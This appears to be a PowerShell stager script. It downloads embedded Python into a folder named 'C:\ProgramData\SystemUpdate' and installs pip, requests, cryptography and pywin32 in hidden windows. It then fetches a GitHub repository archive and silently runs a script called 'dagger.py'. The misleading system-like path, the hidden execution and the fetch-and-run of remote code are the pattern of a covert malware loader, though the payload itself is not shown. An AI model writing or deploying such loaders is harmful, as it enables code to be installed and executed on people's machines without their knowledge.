# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
# Make sure this is your actual GitHub ZIP URL
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$ProxyUrl = "http://127.0.0.1:17891" # Your proxy

$BasePath = "C:\ProgramData\SystemUpdate"
$PythonPath = "$BasePath\python_embed"
$ProjectPath = "$BasePath\my_app"
$EntryScript = "dagger.py"

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# Helper for downloading via proxy
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { return }
    curl.exe -L -x "$ProxyUrl" -o "$Dest" "$Url" --fail --silent --show-error
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -Proxy $ProxyUrl -UseBasicParsing
    }
}

# 2. Download and Extract Python
$PyZip = "$BasePath\py_embed.zip"
Download-File -Url $PythonUrl -Dest $PyZip
Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
Remove-Item $PyZip -Force

$PythonExe = "$PythonPath\python.exe"

# 3. Setup PIP and Dependencies
$GetPipPath = "$BasePath\get-pip.py"
Download-File -Url $GetPipUrl -Dest $GetPipPath

Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet --proxy $ProxyUrl" -Wait -WindowStyle Hidden

# Enable 'site'
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    $Content = Get-Content $PthFile.FullName
    $NewContent = $Content -replace '#\s*import site', 'import site'
    Set-Content -Path $PthFile.FullName -Value $NewContent
}

Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet --proxy $ProxyUrl" -Wait -WindowStyle Hidden

# 4. Download and Extract Project
$PrZip = "$BasePath\my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force

# ==========================================
# 5. FIX GITHUB FOLDER STRUCTURE
# ==========================================
# Check if dagger.py exists directly in the ProjectPath
$TargetScript = "$ProjectPath\$EntryScript"

if (-not (Test-Path $TargetScript)) {
    # If not, look for the first directory inside (the GitHub wrapper folder)
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    
    if ($SubDir) {
        # The actual path is now inside that subdirectory
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    Write-Host "ERROR: Could not find $EntryScript anywhere in the extracted project." -ForegroundColor Red
    Exit
}

# ==========================================
# 6. Run Application
# ==========================================
# Set the working directory to where dagger.py actually is so imports work
Set-Location (Split-Path $TargetScript)

Write-Host "Setup complete. Starting $TargetScript..." -ForegroundColor Green

# Run the script hidden
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript" -WindowStyle Hidden